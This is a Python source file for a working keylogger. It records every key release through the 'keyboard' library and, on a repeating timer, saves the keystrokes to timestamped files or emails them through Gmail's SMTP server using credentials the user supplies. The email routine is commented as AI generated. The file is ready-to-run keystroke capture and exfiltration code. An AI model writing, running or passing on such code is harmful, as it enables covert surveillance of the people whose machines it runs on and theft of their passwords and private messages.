import keyboard
import smtplib
import threading
from datetime import datetime
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText


class Keylogger:
    def __init__(self, interval, method, email=None, password=None):
        self.interval = interval
        self.method = method
        self.log = ""
        self.email = email
        self.password = password
        self.stop_flag = False

    def key_press(self, event):
        key = event.name # pressed key variable
        if len(key) > 1: # if pressed key is not a regular key
            if key == "space":
                key = " "
            elif key == "enter":
                key = "[ENTER]\n"
            elif key == "decimal":
                key = "."
            else:
                key = f"[{key.upper()}]"
        self.log += key # add key to 'log' variable

    def create_filename(self):
        timestamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S") # get date and time in format 2025-03-19_12-59-22
        filename = f"logfile_{timestamp}.txt" # add 'logfile' prefix
        return filename

    def save_to_file(self):
        filename = self.create_filename() # using the previous methode get file name
        with open(filename, "w") as fp:
            fp.write(self.log)
        print(f"Logs saved to {filename}") # user experience prints

    def send_email(self):  # AI generated code block
        try:
            # Create a MIMEMultipart object to compose the email
            msg = MIMEMultipart()

            # Set the sender, recipient, and subject of the email
            msg['From'] = self.email  # Sender's email address
            msg['To'] = self.email  # Recipient's email address (same as sender in this case)
            msg['Subject'] = "Keylogger Logs"  # Subject of the email

            # Attach the log data as the body of the email
            body = self.log  # The collected keystroke logs
            msg.attach(MIMEText(body, 'plain'))  # Attach the log as plain text

            # Connect to the SMTP server (Gmail in this case)
            server = smtplib.SMTP('smtp.gmail.com', 587)  # Gmail's SMTP server and port
            server.starttls()  # Start TLS encryption for secure communication
            server.login(self.email, self.password)  # Log in to the email account
            server.sendmail(self.email, self.email, msg.as_string())  # Send the email
            server.quit()  # Close the connection to the SMTP server

            # Notify the user that the logs were sent successfully
            print("Logs sent via email")
        except Exception as e:
            # Handle any errors that occur during the email sending process
            print(f"Failed to send email: {e}") #

    def report(self):
        if self.method == "file": # if user chose file
            self.save_to_file()
        elif self.method == "email" and self.email and self.password: # if user chose email and the value email and password are set
            self.send_email()
        else:
            raise ValueError("Invalid method or missing email/password") # Error handeling ofc

        if not self.stop_flag: # if logger is still running
            self.log = "" # reset the 'log' variable
            timer = threading.Timer(self.interval, self.report) # schedule the next report, after seconds amount (interval) run the function/method 'report' from this object
            timer.start() # start the set timer

    def start(self):
        keyboard.on_release(callback=self.key_press) # send keys to the methode key_press as 'event'
        self.report() # start the program by running the 'report' methode
        print("Keylogger started. Press 'ctrl+esc' to stop.")
        keyboard.wait('ctrl+esc') # waits until ctrl and esc combination are pressed
        self.stop() # run methode 'stop' to stop the keylogger

    def stop(self):
        self.stop_flag = True # stop the keylogger
        print("Keylogger stopped.")


def main():
    interval_input = int(input("Interval in seconds (for how often logs are written or sent): ")) # asks user how often u want logs to be written
    method_input = input("Method (email/file): ").lower() # asks user for methode

    email = None # sets email/passwd to none, good for error handeling
    password = None
    if method_input == "email":
        email = input("Enter your email: ")
        password = input("Enter your email password: ")

    keylogger = Keylogger(interval=interval_input, method=method_input, email=email, password=password)
    keylogger.start()


if __name__ == "__main__":
    main()